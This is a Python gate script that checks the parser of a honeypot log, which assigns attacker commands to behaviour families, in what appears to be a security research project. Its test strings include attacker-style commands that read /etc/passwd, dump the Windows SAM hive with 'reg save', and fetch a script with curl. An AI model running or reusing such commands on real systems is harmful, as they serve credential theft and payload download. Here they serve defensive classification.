"""Task 3.1 / gate — verify the honeypot log parser.

Usage:
    python scripts/23_verify_task_3_1.py
"""

from __future__ import annotations

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from gnsr.common.paths import PROJECT_ROOT, REPORTS_DIR  # noqa: E402
from gnsr.granular.behavior_table import CONDITION_ATTRS, FAMILIES  # noqa: E402
from gnsr.reasoning.log_parser import (  # noqa: E402
    Observation,
    condition_vector,
    observations_to_rows,
    parse_jsonl,
    session_features,
)

FIXTURE = PROJECT_ROOT / "tests" / "fixtures" / "sample_session.jsonl"
REPORT = REPORTS_DIR / "task_3_1_report.md"


def main() -> int:
    if not FIXTURE.exists():
        print(f"[verify] missing {FIXTURE}")
        return 1

    sessions = parse_jsonl(FIXTURE)
    checks: list[tuple[bool, str, str]] = []

    def add(ok: bool, name: str, detail: str = "") -> None:
        checks.append((bool(ok), name, detail))

    add(len(sessions) == 2, "parses 2 sessions", f"got {len(sessions)}")
    add(len(sessions[0]) == 8 and len(sessions[1]) == 4, "session command counts",
        f"{len(sessions[0])} and {len(sessions[1])}")

    # every observation yields a complete, in-vocabulary attribute row
    rows = [r for s in sessions for r in observations_to_rows(s)]
    add(len(rows) == 12, "12 observations -> 12 attribute rows", f"got {len(rows)}")
    missing = [r for r in rows for a in CONDITION_ATTRS if r.get(a) in (None, "")]
    add(not missing, "no empty condition attributes")
    add(all(r["binary_family"] in FAMILIES for r in rows),
        "every family is in the declared vocabulary")
    add(all(len(condition_vector(r)) == len(CONDITION_ATTRS) for r in rows),
        "condition vectors have the canonical length")

    # golden mappings (including the scope's own example: sudo -l)
    def fam(cmd: str) -> str:
        return Observation(session_id="t", index=0, command=cmd).attributes()["binary_family"]

    add(fam("sudo -l") == "execution", "golden: 'sudo -l' -> execution", fam("sudo -l"))
    add(fam("cat /etc/passwd") == "file_ops", "golden: 'cat /etc/passwd' -> file_ops")
    add(fam("curl -s http://x/y -o /tmp/p.sh") == "network_transfer",
        "golden: curl download -> network_transfer")
    add(fam("reg save HKLM\\SAM sam.hiv") == "persistence", "golden: reg save -> persistence")

    # context features
    f = session_features(sessions[0])
    add(f["n_commands"] == 8 and f["any_network"] is True,
        "session features computed", f"families={f['distinct_families']}")
    add(session_features(sessions[1])["any_elevation"] is True,
        "elevation detected in session 2")

    add(REPORT.exists(), "report emitted", REPORT.name)

    passed = sum(1 for ok, _, _ in checks if ok)
    width = max(len(n) for _, n, _ in checks)
    for ok, name, detail in checks:
        print(f"  [{'PASS' if ok else 'FAIL'}] {name:<{width}}  {detail}")
    print(f"\n[verify] {passed}/{len(checks)} checks passed")
    if passed != len(checks):
        print("[verify] GATE FAILED")
        return 1
    print("[verify] GATE PASSED -- Task 3.1 complete")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
